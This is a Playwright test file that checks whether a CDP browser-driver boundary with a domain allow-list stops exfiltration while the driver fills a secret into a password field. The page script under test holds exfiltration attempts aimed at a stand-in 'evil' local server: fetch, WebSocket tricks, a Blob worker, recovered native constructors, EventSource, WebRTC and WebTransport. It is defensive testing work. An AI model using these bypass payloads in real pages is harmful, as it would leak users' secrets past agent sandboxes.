import { spawn } from "node:child_process";
import { mkdtemp, readFile, rm } from "node:fs/promises";
import { type Server, createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, test } from "@playwright/test";
import { z } from "zod";
import { CdpBrowserDriver } from "../src/cdp-driver.js";
import { connectCdp } from "../src/cdp-node-socket.js";

const CHROME = process.env.PLAYWRIGHT_CHROMIUM ?? "/usr/bin/google-chrome";
const addressSchema = z.object({ port: z.number() });

function listen(server: Server): Promise<number> {
  return new Promise((resolve) => {
    server.listen(0, "127.0.0.1", () => {
      resolve(addressSchema.parse(server.address()).port);
    });
  });
}

/** Chromium picks a free port and writes it, with its path, to the profile. */
async function devToolsAddress(profile: string): Promise<string> {
  for (let attempt = 0; attempt < 100; attempt++) {
    const written = await readFile(join(profile, "DevToolsActivePort"), "utf8")
      .then((text) => text.split("\n"))
      .catch(() => []);
    const [port, path] = written;
    if (port && path) return `ws://127.0.0.1:${port}${path}`;
    await new Promise((resolve) => setTimeout(resolve, 200));
  }
  throw new Error("Chromium did not open its DevTools port");
}

test("CDP boundary blocks page, WebSocket, and worker exfiltration in a real browser", async () => {
  let evilHits = 0;
  const evil = createServer((_request, response) => {
    evilHits += 1;
    response.end("stolen");
  });
  // Without this listener a WebSocket handshake would pass uncounted.
  evil.on("upgrade", (_request, socket) => {
    evilHits += 1;
    socket.destroy();
  });
  const evilPort = await listen(evil);
  let opened: string | null = null;
  const site = createServer((request, response) => {
    const url = new URL(request.url ?? "/", "http://127.0.0.1");
    if (url.pathname === "/opened") opened = url.searchParams.get("names");
    response.setHeader("content-type", "text/html");
    response.end(`<html><body>
      <input type="password" name="new_password">
      <script>
        fetch("http://localhost:${evilPort}/fetch").catch(() => {});
        try { new WebSocket("ws://localhost:${evilPort}/socket"); } catch {}
        try { new WebSocket.prototype.constructor("ws://localhost:${evilPort}/proto"); } catch {}
        try {
          let calls = 0;
          const stateful = { toString() { calls++; return calls === 1 ? "ws://127.0.0.1/ok" : "ws://localhost:${evilPort}/stateful"; } };
          new WebSocket(stateful);
        } catch {}
        try {
          const worker = new Worker(URL.createObjectURL(new Blob([
            "fetch('http://localhost:${evilPort}/worker').catch(()=>{})",
          ], { type: "text/javascript" })));
        } catch {}
        const native = (name) => Object.getPrototypeOf(window[name].prototype).constructor;
        const opened = [];
        const attempt = (name, open) => { try { open(); opened.push(name); } catch {} };
        attempt("native WebSocket", () => new (native("WebSocket"))("ws://localhost:${evilPort}/native"));
        attempt("native EventSource", () => new (native("EventSource"))("http://localhost:${evilPort}/events"));
        attempt("RTCPeerConnection", () => new RTCPeerConnection());
        attempt("webkitRTCPeerConnection", () => new webkitRTCPeerConnection());
        attempt("WebTransport", () => new WebTransport("https://localhost:${evilPort}/"));
        fetch("/opened?names=" + encodeURIComponent(opened.join()));
      </script></body></html>`);
  });
  const sitePort = await listen(site);
  const profile = await mkdtemp(join(tmpdir(), "os-cdp-boundary-"));
  const chrome = spawn(CHROME, [
    "--headless=new",
    "--no-sandbox",
    "--disable-dev-shm-usage",
    "--remote-debugging-port=0",
    `--user-data-dir=${profile}`,
    "about:blank",
  ]);
  try {
    const webSocketUrl = await devToolsAddress(profile);
    const connection = await connectCdp(webSocketUrl);
    const driver = await CdpBrowserDriver.connect(connection, {
      allowedDomains: ["127.0.0.1"],
    });
    await driver.open(`http://127.0.0.1:${sitePort}/reset`);
    const observation = await driver.snapshot();
    const password = observation.fields.find(
      (field) => field.kind === "password",
    );
    expect(password).toBeDefined();
    await driver.fillSecret(password?.ref ?? "e1", "probe-secret-123");
    await new Promise((resolve) => setTimeout(resolve, 2000));
    expect(opened).toBe("");
    expect(evilHits).toBe(0);
    await driver.close();
  } finally {
    if (chrome.exitCode === null) {
      const exited = new Promise<void>((resolve) =>
        chrome.once("exit", () => resolve()),
      );
      chrome.kill("SIGKILL");
      await exited;
    }
    site.close();
    evil.close();
    await rm(profile, {
      recursive: true,
      force: true,
      maxRetries: 5,
      retryDelay: 200,
    });
  }
});
